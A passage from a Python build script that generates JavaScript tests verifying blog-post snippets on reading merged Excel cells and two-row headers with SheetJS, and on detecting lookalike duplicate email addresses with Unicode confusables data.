  assert.deepStrictEqual(text(title.notes), ['A2:D2: row 2 skipped: "Europe" spans the table', 'A4:D5: rows 4-5 skipped: "Total in EUR" spans the table']);
  assert.deepStrictEqual(title.problems, []);
  // A number across the whole table: skipped and reported.
  const total = run([["North", "Ana", 1, ""], [500, "", "", ""]], ["A3:D3"]);
  assert.deepStrictEqual([total.records.length, text(total.problems)], [1, ["A3:D3: row 3 skipped: 500 spans the table"]]);
  // Some columns of one row: kept in the first column, reported. An empty merge: left alone.
  const part = run([["North", "Ana", "long note", ""], ["South", "Bo", "", ""]], ["C2:D2", "C3:D3"]);
  assert.deepStrictEqual(text(part.problems), ['C2:D2: covers 2 columns; "long note" is read into C2 only']);
  assert.deepStrictEqual(part.records[0].values, { Region: "North", Rep: "Ana", Amount: "long note", Note: "" });
  // Several rows and columns: reported; the rows are still read.
  const block = run([["North", "", 1, ""], ["", "", 2, ""], ["South", "Cy", 3, ""]], ["A2:B3"]);
  assert.deepStrictEqual(text(block.problems), ['A2:B3: covers 2 rows and 2 columns; "North" is read into A2 only']);
  assert.deepStrictEqual(block.records.map((r) => [r.row, r.values.Region]), [[2, "North"], [3, ""], [4, "South"]]);
  // Starts in the header, ends in the data: reported, unless the rows it reaches are empty.
  const down = run([["", "Ana", 1, ""]], ["A1:A2"]);
  assert.deepStrictEqual(down.records.map((r) => r.values.Rep), ["Ana"]); // records are still returned
  assert.deepStrictEqual(text(down.problems), ["A1:A2: runs from the header into the data; the header may have two rows"]);
  const downEmpty = run([["", "", "", ""], ["North", "Ana", 1, ""]], ["A1:A2"]);
  assert.deepStrictEqual([downEmpty.problems, downEmpty.records.map((r) => r.row)], [[], [3]]);
});
ok("md: hidden values, empty rows and merges outside the table", () => {
  // A value stored under a merge is hidden in Excel: reported and not imported.
  const hidden = readMergedTable(mdBook([["Region", "Rep"], ["North", "Ana"], ["South", "Bo"]], ["A2:A3"]));
  assert.deepStrictEqual(hidden.records.map((r) => r.values.Region), ["North", "North"]);
  assert.deepStrictEqual(text(hidden.problems), ['A2:A3: hides "South" in A3']);
  const across = readMergedTable(mdBook([["Name", "Note", "Amount"], ["Ana", "long note", 5]], ["B2:C2"]));
  assert.deepStrictEqual(text(across.problems), ["B2:C2: hides 5 in C2", 'B2:C2: covers 2 columns; "long note" is read into B2 only']);
  assert.deepStrictEqual(across.records[0].values, { Name: "Ana", Note: "long note", Amount: "" });
  // A row that is empty in the file is skipped, even inside a merge.
  const gap = readMergedTable(mdBook([["Region", "Rep"], ["North", "Ana"], ["", ""], ["", "Bo"]], ["A2:A4"]));
  assert.deepStrictEqual(gap.records.map((r) => [r.row, r.values.Region, r.values.Rep]), [[2, "North", "Ana"], [4, "North", "Bo"]]);
  assert.deepStrictEqual(text(gap.notes), ['A2:A4: "North" copied into A4']);
  // An empty merged cell fills nothing and adds no note.
  const empty = readMergedTable(mdBook([["Region", "Rep"], ["", "Ana"], ["", "Bo"]], ["A2:A3"]));
  assert.deepStrictEqual([empty.notes, empty.problems], [[], []]);
  // A stray comment right of the table does not make a row data or get a label copied in.
  const comment = readMergedTable(mdBook([["Region", "Rep", "", ""], ["North", "Ana", "", ""], ["", "", "", "check"], ["", "Bo", "", ""]], ["A2:A4"]));
  assert.deepStrictEqual(comment.records.map((r) => [r.row, r.values.Region, r.values.Rep]), [[2, "North", "Ana"], [4, "North", "Bo"]]);
  assert.deepStrictEqual(text(comment.notes), ['A2:A4: "North" copied into A4']);
  // A number merged past the last row: the message counts the rows that exist.
  const pastNum = readMergedTable(mdBook([["Rep", "Amount"], ["Ana", 5], ["Bo", ""]], ["B2:B9"]));
  assert.deepStrictEqual(text(pastNum.problems), ["B2:B9: covers 2 rows; 5 is read into B2 only"]);
  // Limits stated in the post: a label alone on its row becomes a record with only that label;
  // in a one-column table a footnote merged down is copied like a label.
  const alone = readMergedTable(mdBook([["Region", "Rep", "Invoice", "Amount"], ["North", "", "", ""], ["", "Ana", "INV-1", 100], ["", "Bo", "INV-2", 90]], ["A2:A4"]));
  assert.deepStrictEqual(alone.records[0], { row: 2, values: { Region: "North", Rep: "", Invoice: "", Amount: "" } });
  assert.strictEqual(alone.records.length, 3);
  const oneCol = readMergedTable(mdBook([["Name"], ["Ana"], ["Note"], [""]], ["A3:A4"]));
  assert.deepStrictEqual(oneCol.records.map((r) => r.values.Name), ["Ana", "Note"]);
  // A merge past the last row fills only the rows that exist.
  const past = readMergedTable(mdBook([["Region", "Rep"], ["West", "Ed"], ["", "Fay"]], ["A2:A9"]));
  assert.deepStrictEqual(text(past.notes), ['A2:A9: "West" copied into A3']);
  // A stray cell right of the table does not widen it; a merge there is ignored.
  const stray = readMergedTable(mdBook([["Name", "Rep", "", ""], ["Ana", "x", "", ""], ["Note", "", "", "?"], ["Bo", "y", "logo", ""]], ["A3:B3", "C4:D5"]));
  assert.deepStrictEqual(text(stray.notes), ['A3:B3: row 3 skipped: "Note" spans the table']);
  assert.deepStrictEqual(stray.problems, []);
  assert.deepStrictEqual(stray.columns, ["Name", "Rep"]);
  // A merge above the header (a title) is ignored when headerTop is set.
  const titled = readMergedTable(mdBook([["Sales export", ""], ["Region", "Rep"], ["North", "Ana"], ["", "Bo"]], ["A1:B1", "A3:A4"]), 1);
  assert.deepStrictEqual(titled.records.map((r) => [r.row, r.values.Region]), [[3, "North"], [4, "North"]]);
  assert.deepStrictEqual(titled.problems, []);
});
ok("md: header checks", () => {
  // A header merged across columns is refused, with no records.
  const q = readMergedTable(mdBook([["Region", "Q1", ""], ["", "Revenue", "Cost"], ["North", 1, 2]], ["B1:C1"]));
  assert.deepStrictEqual([q.records, text(q.problems)], [[], ["B1:C1: header cell merged across columns; this code reads a one-row header only"]]);
  const amount = readMergedTable(mdBook([["Name", "Amount", ""], ["Ana", 1, 2]], ["B1:C1"]));
  assert.strictEqual(amount.problems.length, 1);
  // A title merged across above headerTop is not a header merge.
  const titled = readMergedTable(mdBook([["Sales", "", ""], ["Name", "Rep", "City"], ["Ana", "x", "y"]], ["A1:C1"]), 1);
  assert.deepStrictEqual(titled.problems, []);
  // Repeated names (any case) and data without a name are reported.
  const t = readMergedTable(mdBook([["Name", "name", "", "Email"], ["Ana", "x", "y", "a@b.co"]], []));
  assert.deepStrictEqual(text(t.problems), ["C1: has data but no column name", 'B1: repeats the column name "name"']);
  assert.deepStrictEqual(t.columns, ["Name", "name", "Email"]);
  // A column with neither name nor data is dropped quietly.
  const quiet = readMergedTable(mdBook([["Name", "", "Email"], ["Ana", "", "a@b.co"]], []));
  assert.deepStrictEqual([quiet.problems, Object.keys(quiet.records[0].values)], [[], ["Name", "Email"]]);
  // No names in the header row.
  const none = readMergedTable(mdBook([["", ""], ["Name", "Email"]], []));
  assert.deepStrictEqual(text(none.problems), ["A1: the header row has no column names; if the header is lower, pass its index as headerTop"]);
  // An empty sheet.
  const book = XLSX.utils.book_new();
  XLSX.utils.book_append_sheet(book, XLSX.utils.aoa_to_sheet([]), "S");
  const blank = readMergedTable(XLSX.write(book, { type: "buffer", bookType: "xlsx" }));
  assert.strictEqual(blank.problems.length, 1);
  // A column called __proto__ is an own property, not the prototype.
  const proto = readMergedTable(mdBook([["__proto__", "Name"], ["x", "Ana"]], []));
  assert.strictEqual(Object.getPrototypeOf(proto.records[0].values), Object.prototype);
  assert.strictEqual(Object.getOwnPropertyDescriptor(proto.records[0].values, "__proto__").value, "x");
  // Header names are trimmed.
  assert.deepStrictEqual(readMergedTable(mdBook([[" Name "], ["Ana"]], [])).columns, ["Name"]);
});
ok("md: a sheet that does not start at A1 keeps Excel addresses and row numbers", () => {
  const bytes = mdBook([["Region", "Rep"], ["North", "Ana"], ["", "Bo"], ["Total", ""]], ["B4:B5", "B6:C6"], "B3");
  const { origin, merges } = readXlsx(bytes);
  assert.deepStrictEqual([origin, merges[0]], [{ r: 2, c: 1 }, { address: "B4:B5", top: 1, bottom: 2, left: 0, right: 0 }]);
  const t = readMergedTable(bytes);
  assert.deepStrictEqual(t.records, [{ row: 4, values: { Region: "North", Rep: "Ana" } }, { row: 5, values: { Region: "North", Rep: "Bo" } }]);
  assert.deepStrictEqual(text(t.notes), ['B4:B5: "North" copied into B5', 'B6:C6: row 6 skipped: "Total" spans the table']);
});
ok("md: readXlsx refuses files that are not .xlsx", () => {
  assert.throws(() => readXlsx(new TextEncoder().encode("Region,Rep\nNorth,Ana\n")), TypeError);
  assert.throws(() => readXlsx(new Uint8Array([0xd0, 0xcf, 0x11, 0xe0])), TypeError);
  assert.throws(() => readXlsx(new Uint8Array([])), TypeError);
  // A damaged zip: SheetJS throws.
  assert.throws(() => readXlsx(new Uint8Array([0x50, 0x4b, 3, 4, 0, 0, 0, 0])));
  // An ArrayBuffer works as well as a Uint8Array.
  const u8 = new Uint8Array(ordersBytes);
  assert.deepStrictEqual(readXlsx(u8.buffer.slice(u8.byteOffset, u8.byteOffset + u8.length)).merges.length, 2);
});
ok("md: snippets have no invisible characters", () => {
  for (const s of %%MD_ALL_JSON%%) assert(!/[\u00a0\u00ad\u200b-\u200f\u2028\u2029\u202f\u2060\u3000\ufeff]/.test(s));
});
}
"""
MD_READ_CJS = MD_READ.replace('// npm install https://cdn.sheetjs.com/xlsx-0.20.3/xlsx-0.20.3.tgz\nimport * as XLSX from "xlsx";\n', '')
assert MD_READ_CJS != MD_READ
MD_TESTS = MD_TESTS.replace("%%MD_READ_CJS%%", MD_READ_CJS)
for _k in _md_names:
    MD_TESTS = MD_TESTS.replace("%%" + _k + "%%", globals()[_k])
    MD_TESTS = MD_TESTS.replace("%%" + _k + "_JSON%%", _json.dumps(globals()[_k]))
MD_TESTS = MD_TESTS.replace("%%MD_ALL_JSON%%", _json.dumps([globals()[k] for k in _md_names]))
MD_TESTS = MD_TESTS.replace("%%XLSX_VERSION%%", "0.20.3")
out += MD_TESTS

_th_names = ["TH_PROBLEM", "TH_READ", "TH_EXAMPLE", "TH_REFUSED"]
TH_TESTS = r"""
// --- blog/read-two-row-excel-header-sheetjs ---
{
const XLSX = require(process.env.XLSX_MODULE || "xlsx");
const fs = require("fs");
const path = require("path");
%%TH_READ_CJS%%
// tests/fixtures/sales-*.xlsx were written by openpyxl 3.1.5 (tools/make_sales_fixture.py).
const salesBook = XLSX.read(fs.readFileSync(path.join(__dirname, "fixtures", "sales-two-row-header.xlsx")));
const sales = salesBook.Sheets[salesBook.SheetNames[0]];
const centeredBook = XLSX.read(fs.readFileSync(path.join(__dirname, "fixtures", "sales-center-across.xlsx")));
const centered = centeredBook.Sheets[centeredBook.SheetNames[0]];
// Writes rows and merges to .xlsx and reads them back, like an uploaded file.
const thSheet = (rows, merges = [], origin) => {
  const sheet = XLSX.utils.aoa_to_sheet(rows, origin ? { origin } : undefined);
  if (origin) sheet["!ref"] = XLSX.utils.encode_range({ s: XLSX.utils.decode_cell(origin), e: XLSX.utils.decode_range(sheet["!ref"]).e });
  sheet["!merges"] = merges.map((a) => XLSX.utils.decode_range(a));
  const book = XLSX.utils.book_new();
  XLSX.utils.book_append_sheet(book, sheet, "S");
  const back = XLSX.read(XLSX.write(book, { type: "buffer", bookType: "xlsx" }));
  return back.Sheets[back.SheetNames[0]];
};
const thError = (sheet) => {
  try { readTwoRowTable(sheet); } catch (e) {
    assert.strictEqual(e.message, e.problems.join("\n"));
    return e.problems;
  }
  throw new Error("expected readTwoRowTable to throw");
};
const show = (v) => typeof v === "string" ? "'" + v + "'" : String(v);

ok("th: SheetJS %%XLSX_VERSION%%: the problem lines give what the comments say", () => {
  assert.strictEqual(XLSX.version, "%%XLSX_VERSION%%");
  const src = %%TH_PROBLEM_JSON%%;
  const lines = src.split("\n").filter((l) => l && !l.startsWith("//"));
  const setup = lines.filter((l) => l.startsWith("const ")).join("\n");
  let checked = 0;
  for (const line of lines.filter((l) => !l.startsWith("const "))) {
    const m = /^(.*?);\s*\/\/ (.*?)(\s{2,}\(.*\))?$/.exec(line);
    const got = new Function("XLSX", "workbook", setup + "\nreturn (" + m[1] + ");")(XLSX, salesBook);
    assert.strictEqual(show(got), m[2].trim(), line);
    checked++;
  }
  assert.strictEqual(checked, 3);
  // The merges SheetJS reports, and the empty cells they cover.
  assert.deepStrictEqual(sales["!merges"].map((m) => XLSX.utils.encode_range(m)).sort(), ["A1:A2", "B1:B2", "C1:D1", "E1:F1"]);
  for (const a of ["A2", "B2", "D1", "F1"]) assert.strictEqual(sales[a], undefined, a);
});
ok("th: the example gives the output in its comments", () => {
  const { columns, records } = readTwoRowTable(sales);
  const src = %%TH_EXAMPLE_JSON%%;
  assert(src.includes("// columns: " + columns.join(", ") + "\n"));
  const r1 = "{ " + Object.entries(records[1]).map(([k, v]) => (/^\w+$/.test(k) ? k : "'" + k + "'") + ": " + show(v)).join(", ") + " }";
  const shown = src.slice(src.indexOf("// records[1]: ") + 15, src.indexOf("\n  showPreview")).replace(/\n\s*\/\/\s*/g, " ");
  assert.strictEqual(shown, r1);
  assert.strictEqual(records.length, 3);
  assert.deepStrictEqual(records[2], { Region: "South", Rep: "Cy", "Q1 Revenue": 70, "Q1 Cost": 30, "Q2 Revenue": 75, "Q2 Cost": 35 });
  // The example imports the function from the module the post asks you to create.
  assert(src.includes('from "./read-two-row-table.js"'));
  assert(%%TH_READ_JSON%%.includes("export function readTwoRowTable"));
});
ok("th: labels centered over columns without a merge are refused as in the post", () => {
  const expected = %%TH_REFUSED_JSON%%.split("\n").filter((l) => l && !l.startsWith("//"));
  assert.deepStrictEqual(thError(centered), expected);
  assert.strictEqual(centered["!merges"].length, 2); // only Region and Rep are merged
});
ok("th: every refusal in the table", () => {
  const head = [["Name", "Q1", "", "Q2", ""], ["", "Revenue", "Cost", "Revenue", "Cost"], ["Ana", 1, 2, 3, 4]];
  const good = ["A1:A2", "B1:C1", "D1:E1"];
  assert.deepStrictEqual(readTwoRowTable(thSheet(head, good)).columns, ["Name", "Q1 Revenue", "Q1 Cost", "Q2 Revenue", "Q2 Cost"]);
  // Merged in the second header row.
  assert.deepStrictEqual(thError(thSheet(head, [...good, "B2:C2"])), ["B2:C2: merged in the second header row"]);
  // A merge from the header into the data.
  assert.deepStrictEqual(thError(thSheet(head, ["A1:A3", "B1:C1", "D1:E1"])), ["A1:A3: reaches below the header"]);
  // Three header rows: the second row has a merge of its own.
  const three = [["Name", "2026", "", "", ""], ["", "Q1", "", "Q2", ""], ["", "Revenue", "Cost", "Revenue", "Cost"], ["Ana", 1, 2, 3, 4]];
  assert.deepStrictEqual(thError(thSheet(three, ["A1:A3", "B1:E1", "B2:C2", "D2:E2"])),
    ["A1:A3: reaches below the header", "B2:C2: merged in the second header row", "D2:E2: merged in the second header row", "row 1: no group label covers two columns; is this a one-row header?", 'E2: "2026" is used twice']);
  // A one-row header: no merge across columns, so row 2 would be read as names.
  assert.deepStrictEqual(thError(thSheet([["Name", "Email"], ["Ana", "ana@example.com"], ["Bo", "bo@example.com"]])),
    ["row 1: no group label covers two columns; is this a one-row header?"]);
  // A column with data but no name.
  assert.deepStrictEqual(thError(thSheet([["Name", "Q1", "", ""], ["", "Revenue", "Cost", ""], ["Ana", 1, 2, "late"]], ["A1:A2", "B1:C1"])),
    ["D2: the column has data but no name"]);
  // A name used twice, ignoring case: a label merged across and down.
  assert.deepStrictEqual(thError(thSheet([["Name", "", "Q1", ""], ["", "", "Revenue", "Cost"], ["Ana", "x", 1, 2]], ["A1:B2", "C1:D1"])),
    ['B2: "Name" is used twice']);
  assert.deepStrictEqual(thError(thSheet([["Q1", "", "q1", ""], ["Cost", "Cost", "COST", "x"], [1, 2, 3, 4]], ["A1:B1", "C1:D1"])),
    ['B2: "Q1 Cost" is used twice', 'C2: "q1 COST" is used twice']);
  // A sub-label without a group, next to grouped columns.
  assert.deepStrictEqual(thError(thSheet([["Q1", "", ""], ["Revenue", "Cost", "Notes"], [1, 2, "x"]], ["A1:B1"])),
    ['C2: "Notes" has no group label above it']);
  // Group labels typed over every column, without merges, are accepted.
  assert.deepStrictEqual(readTwoRowTable(thSheet([["Name", "Q1", "Q1"], ["", "Revenue", "Cost"], ["Ana", 1, 2]], ["A1:A2"])).columns,
    ["Name", "Q1 Revenue", "Q1 Cost"]);
  // A title merged across the whole table, inside the stored range.
  assert.deepStrictEqual(thError(thSheet([["Sales report", "", ""], ["Name", "Q1", ""], ["", "Revenue", "Cost"], ["Ana", 1, 2]], ["A1:C1", "A2:A3", "B2:C2"])),
    ["A1:C1: spans the whole table; is it a title?", "A2:A3: merged in the second header row", "B2:C2: merged in the second header row",
     "row 1: no group label covers two columns; is this a one-row header?", 'B2: "Q1" has no group label above it', "C2: the column has data but no name"]);
  // The header-row post's workflow: move the stored range past a merged title.
  const report = thSheet([["Sales report", "", ""], ["Name", "Q1", ""], ["", "Revenue", "Cost"], ["Ana", 1, 2]], ["A1:C1", "A2:A3", "B2:C2"]);
  report["!ref"] = "A2:C4";
  assert.deepStrictEqual(readTwoRowTable(report).records, [{ Name: "Ana", "Q1 Revenue": 1, "Q1 Cost": 2 }]);
  // A merge that starts above the moved range and reaches into the header.
  const tall = thSheet([["Notes", "", ""], ["", "Q1", ""], ["", "Revenue", "Cost"], ["Ana", 1, 2]], ["A1:A3", "B2:C2"]);
  tall["!ref"] = "A2:C4";
  assert.deepStrictEqual(thError(tall), ["A1:A3: starts above the header", "A3: the column has data but no name"]);
  // A merge beside the table (outside the stored range) is ignored.
  const beside = thSheet([["Name", "Q1", ""], ["", "Revenue", "Cost"], ["Ana", 1, 2]], ["A1:A2", "B1:C1", "E1:F1"]);
  assert.deepStrictEqual(readTwoRowTable(beside).columns, ["Name", "Q1 Revenue", "Q1 Cost"]);
  // Dates in the data are not formatted: sheet_to_json returns the serial number.
  const dates = XLSX.utils.aoa_to_sheet([["Name", "Q1", ""], ["", "Due", "Cost"], ["Ana", 46023, 2]]);
  dates.B3.z = "yyyy-mm-dd";
  dates["!merges"] = ["A1:A2", "B1:C1"].map((a) => XLSX.utils.decode_range(a));
  const db = XLSX.utils.book_new(); XLSX.utils.book_append_sheet(db, dates, "S");
  const dback = XLSX.read(XLSX.write(db, { type: "buffer", bookType: "xlsx" }));
  assert.strictEqual(readTwoRowTable(dback.Sheets.S).records[0]["Q1 Due"], 46023);
  assert.strictEqual(dback.Sheets.S.B3.w, "2026-01-01");
  // A merge cut by a narrowed stored range.
  const cut = thSheet([["Name", "", "Q1", ""], ["", "", "Revenue", "Cost"], ["", "Ana", 1, 2]], ["A1:B2", "C1:D1"]);
  cut["!ref"] = "B1:D3";
  assert.deepStrictEqual(thError(cut), ["A1:B2: crosses the table's edge", 'B2: the column has data but no name']);
  // Limit named in the post: a one-row header with a repeated name passes the check.
  const fooled = readTwoRowTable(thSheet([["Name", "Notes", "Notes"], ["Ana", "late", "paid"], ["Bo", "", ""]]));
  assert.deepStrictEqual(fooled.columns, ["Name Ana", "Notes late", "Notes paid"]);
  // Records carry a hidden 0-based __rowNum__.
  const numbered = readTwoRowTable(sales).records;
  assert.deepStrictEqual(numbered.map((r) => r.__rowNum__), [2, 3, 4]);
  assert(!Object.keys(numbered[0]).includes("__rowNum__"));
  // A group spanning every column is read as a title.
  assert.deepStrictEqual(thError(thSheet([["Q1", ""], ["Revenue", "Cost"], [1, 2]], ["A1:B1"])),
    ["A1:B1: spans the whole table; is it a title?", "row 1: no group label covers two columns; is this a one-row header?", 'B2: "Cost" has no group label above it']);
  // An empty sheet.
  assert.deepStrictEqual(thError({}), ["the sheet is empty"]);
  assert.deepStrictEqual(thError(XLSX.utils.aoa_to_sheet([])), ["the sheet is empty"]);
});
ok("th: a CSV has no merges and is refused", () => {
  const book = XLSX.read("Region,Q1,\n,Revenue,Cost\nNorth,1,2\n", { type: "string" });
  const lines = thError(book.Sheets[book.SheetNames[0]]);
  assert.strictEqual(lines[0], "row 1: no group label covers two columns; is this a one-row header?");
});
ok("th: edge cases the post mentions", () => {
  // A column with neither name nor data is left out of the records.
  const gap = readTwoRowTable(thSheet([["Name", "", "Q1", ""], ["", "", "Revenue", "Cost"], ["Ana", "", 1, 2]], ["A1:A2", "C1:D1"]));
  assert.deepStrictEqual(gap.columns, ["Name", "Q1 Revenue", "Q1 Cost"]);
  assert.deepStrictEqual(gap.records, [{ Name: "Ana", "Q1 Revenue": 1, "Q1 Cost": 2 }]);
  // Line breaks and double spaces inside a header cell become one space.
  const wrapped = readTwoRowTable(thSheet([["Name", "Q1\n2026", ""], ["", "Revenue\n(EUR)", "Cost  (EUR)"], ["Ana", 1, 2]], ["A1:A2", "B1:C1"]));
  assert.deepStrictEqual(wrapped.columns, ["Name", "Q1 2026 Revenue (EUR)", "Q1 2026 Cost (EUR)"]);
  // A number as a group label.
  assert.deepStrictEqual(readTwoRowTable(thSheet([["Name", 2026, ""], ["", "Revenue", "Cost"], ["Ana", 1, 2]], ["A1:A2", "B1:C1"])).columns,
    ["Name", "2026 Revenue", "2026 Cost"]);
  // A date as a group label shows the text Excel displays, not the serial number.
  const dated = XLSX.utils.aoa_to_sheet([["Name", 46023, ""], ["", "Revenue", "Cost"], ["Ana", 1, 2]]);
  dated.B1.z = "mmm yyyy";
  dated["!merges"] = [XLSX.utils.decode_range("A1:A2"), XLSX.utils.decode_range("B1:C1")];
  const book = XLSX.utils.book_new(); XLSX.utils.book_append_sheet(book, dated, "S");
  const back = XLSX.read(XLSX.write(book, { type: "buffer", bookType: "xlsx" }));
  assert.deepStrictEqual(readTwoRowTable(back.Sheets.S).columns, ["Name", "Jan 2026 Revenue", "Jan 2026 Cost"]);
  // Blank data rows are skipped; merged data cells keep their value in the first row only.
  const rows = readTwoRowTable(thSheet([["Region", "Q1", ""], ["", "Revenue", "Cost"], ["North", 1, 2], [], ["", 3, 4]], ["A1:A2", "B1:C1", "A3:A5"])).records;
  assert.deepStrictEqual(rows, [{ Region: "North", "Q1 Revenue": 1, "Q1 Cost": 2 }, { Region: "", "Q1 Revenue": 3, "Q1 Cost": 4 }]);
  // A sheet whose stored range starts at C3 keeps Excel addresses.
  const moved = thSheet([["Name", "Q1", ""], ["", "Revenue", "Revenue"], ["Ana", 1, 2]], ["C3:C4", "D3:E3"], "C3");
  assert.strictEqual(moved["!ref"], "C3:E5");
  assert.deepStrictEqual(thError(moved), ['E4: "Q1 Revenue" is used twice']);
  const movedOk = thSheet([["Name", "Q1", ""], ["", "Revenue", "Cost"], ["Ana", 1, 2]], ["C3:C4", "D3:E3"], "C3");
  assert.deepStrictEqual(readTwoRowTable(movedOk).records, [{ Name: "Ana", "Q1 Revenue": 1, "Q1 Cost": 2 }]);
  // A title above the header: move the start of the stored range to the header, as the post says.
  const titled = thSheet([["Sales report 2026"], ["Region", "Q1", ""], ["", "Revenue", "Cost"], ["North", 1, ""]], ["A2:A3", "B2:C2"]);
  assert.deepStrictEqual(thError(titled), ["A2:A3: merged in the second header row", "B2:C2: merged in the second header row", "row 1: no group label covers two columns; is this a one-row header?", 'B2: "Q1" has no group label above it', "C2: the column has data but no name"]);
  const range = XLSX.utils.decode_range(titled["!ref"]); range.s.r = 1; titled["!ref"] = XLSX.utils.encode_range(range);
  assert.deepStrictEqual(readTwoRowTable(titled).records, [{ Region: "North", "Q1 Revenue": 1, "Q1 Cost": "" }]); // defval: ""
  // A header with no data rows gives no records.
  assert.deepStrictEqual(readTwoRowTable(thSheet([["Name", "Q1", ""], ["", "Revenue", "Cost"]], ["A1:A2", "B1:C1"])).records, []);
});
ok("th: snippets have no invisible characters", () => {
  for (const s of %%TH_ALL_JSON%%) assert(!/[\u00a0\u00ad\u200b-\u200f\u2028\u2029\u202f\u2060\u3000\ufeff]/.test(s));
});
}
"""
TH_READ_CJS = TH_READ.replace('// npm install https://cdn.sheetjs.com/xlsx-0.20.3/xlsx-0.20.3.tgz\nimport * as XLSX from "xlsx";\n', '').replace("export function", "function")
assert TH_READ_CJS != TH_READ and "export" not in TH_READ_CJS and "import" not in TH_READ_CJS
TH_TESTS = TH_TESTS.replace("%%TH_READ_CJS%%", TH_READ_CJS)
for _k in _th_names:
    TH_TESTS = TH_TESTS.replace("%%" + _k + "_JSON%%", _json.dumps(globals()[_k]))
TH_TESTS = TH_TESTS.replace("%%TH_ALL_JSON%%", _json.dumps([globals()[k] for k in _th_names]))
TH_TESTS = TH_TESTS.replace("%%XLSX_VERSION%%", "0.20.3")
out += TH_TESTS
# --- blog/find-lookalike-duplicate-emails-javascript ---
_le_names = ["LE_PROBLEM", "LE_PARSE", "LE_LOAD", "LE_SKELETON", "LE_CLEAN", "LE_FIND", "LE_EXAMPLE", "LE_STORED"]
_le_post = open(os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "content/posts/find-lookalike-duplicate-emails-javascript.html")).read()
_le_table = []
for _a, _b, _row in _re.findall(r'<tr class="le" data-a="([^"]*)" data-b="([^"]*)">(.*?)</tr>', _le_post, _re.S):
    _cells = [_html.unescape(_re.sub(r"<[^>]+>", "", c)).strip() for c in _re.findall(r"<td>(.*?)</td>", _row, _re.S)]
    _le_table.append([_a.encode().decode("unicode_escape"), _b.encode().decode("unicode_escape"), _cells])
assert len(_le_table) == 7, len(_le_table)
assert _ud.name("\u0430") == "CYRILLIC SMALL LETTER A" and _ud.name("\u043e") == "CYRILLIC SMALL LETTER O"
assert "b\u043ebl@example.com" in _le_post and "ex\u0430mple.com" in _le_post
LE_TESTS = r"""
// --- blog/find-lookalike-duplicate-emails-javascript ---
{
%%LE_PARSE%%
%%LE_SKELETON%%
%%LE_CLEAN%%
%%LE_FIND%%
const lePath = require("path").join(__dirname, "fixtures", "confusables-18.0.0.txt");
const leText = require("fs").readFileSync(lePath, "utf8");
const prototypes = parseConfusables(leText);
const same = (a, b) => skeleton(a, prototypes) === skeleton(b, prototypes);
const find = (column, stored) => findLookalikeEmails(column, prototypes, stored);

ok("le: the data file is the version, size and entry count the post names", () => {
  assert(/^# Date: 2026-08-06/m.test(leText) && /^# Version: 18\.0\.0$/m.test(leText));
  assert(leText.includes("https://www.unicode.org/terms_of_use.html"));
  assert.strictEqual(prototypes.size, 6712);
  const bytes = require("fs").statSync(lePath).size;
  assert.strictEqual(Math.round(bytes / 1000), 763);
  for (const level of [6, 9]) { const gz = require("zlib").gzipSync(require("fs").readFileSync(lePath), { level }).length; assert(gz > 130000 && gz < 140000, gz); }
  for (const source of prototypes.keys()) assert.strictEqual([...source].length, 1);
});
ok("le: the two lines quoted in the post", () => {
  assert(/^0430 ;\t0061 ;\tMA\t/m.test(leText) && /^006D ;\t0072 006E ;\tMA\t/m.test(leText));
  assert.strictEqual(prototypes.get("\u0430"), "a");
  assert.strictEqual(prototypes.get("m"), "rn");
});
ok("le: parseConfusables rejects what is not the file", () => {
  const bad = (text, pattern) => assert.throws(() => parseConfusables(text), pattern);
  bad("<!DOCTYPE html>\n<html>", /line 1: not/);
  bad("# confusables.txt\n\n0430 ; 0061\n", /line 3: not/);
  bad("0430 ; 0061 ; MA\nhello ; 0061 ; MA\n", /line 2: not/);
  bad("0430 ; 61 ; MA\n", /line 1: not/);
  bad("", /no entries/);
  bad("# only comments\n\n", /no entries/);
  const small = parseConfusables("0430 ;\t0061 ;\tMA\t# ( \u0430 \u2192 a )\r\n006D ; 0072 006E ; MA\r\n");
  assert.deepStrictEqual([...small], [["\u0430", "a"], ["m", "rn"]]);
});
ok("le: plain-ASCII mappings are the ones the post lists", () => {
  const ascii = [];
  for (let c = 32; c < 127; c++) { const ch = String.fromCharCode(c); if (prototypes.has(ch)) ascii.push(ch + ">" + prototypes.get(ch)); }
  assert.deepStrictEqual(ascii, ['"' + ">''", "%>\u00b0/\u2080", "0>O", "1>l", "I>l", "`>'", "m>rn", "|>l"]);
  assert(!same("vv", "w") && !same("cl", "d"));
  assert.strictEqual(emailKey("b0b@example.com", prototypes), emailKey("Bob@example.com", prototypes));
  assert.notStrictEqual(skeleton("b0b@example.com", prototypes), skeleton("bob@example.com", prototypes)); // why the key lowercases
  assert.strictEqual(emailKey("b|l@x.io", prototypes), emailKey("bll@x.io", prototypes));
  assert.deepStrictEqual(find(["b0b@example.com"], ["bob@example.com"])[0].knownMatches, ["bob@example.com"]);
  assert(same("Ian", "lan") && !same("ian", "lan"));
  assert.deepStrictEqual(find(["Ian@example.com"], ["lan@example.com"]), []);
  // Two rows inside the file, one with a Cyrillic letter: only that row has oddChars.
  assert.deepStrictEqual(find(["bo@example.com", "bo@ex\u0430mple.com"]).map((p) => p.oddChars.length), [0, 1]);
  // Turkish dotted capital I lowercases to i + a combining dot: not matched, like an accent.
  assert.strictEqual("\u0130nfo".toLowerCase(), "i\u0307nfo");
  assert.deepStrictEqual(find(["\u0130nfo@x.io"], ["info@x.io"]), []);
  // The stored email can be the odd one: check it before offering it.
  const [p] = find(["bo@example.com"], ["bo@exa\u200bmple.com"]);
  assert.deepStrictEqual(p.oddChars, []);
  assert.deepStrictEqual(oddChars(p.knownMatches[0], [p.email]), ["\u200b"]);
});
ok("le: the problem lines give what the comment says", () => {
  const src = %%LE_PROBLEM_JSON%%;
  assert.deepStrictEqual(new Function(src.replace(/\nimported\.filter/, "\nreturn imported.filter"))(), []);
  assert(src.includes("// [] - no duplicates found"));
  assert.strictEqual("bo@ex\u0430mple.com".normalize("NFKC").toLowerCase(), "bo@ex\u0430mple.com");
  assert.notStrictEqual("rnia".normalize("NFKC"), "mia");
});
ok("le: the skeleton table in the post matches the data", () => {
  for (const [a, b, [shownA, shownB, , answer]] of %%LE_TABLE_JSON%%) {
    const show = (v) => v.replace(/\u200b/g, "\\u200b");
    assert.strictEqual(shownA, show(a)); assert.strictEqual(shownB, show(b));
    assert.strictEqual(same(a, b) ? "yes" : "no", answer, a + " / " + b);
    assert.notStrictEqual(a, b);
  }
  assert.strictEqual(skeleton("anna@example.com", prototypes), "anna@exarnple.corn");
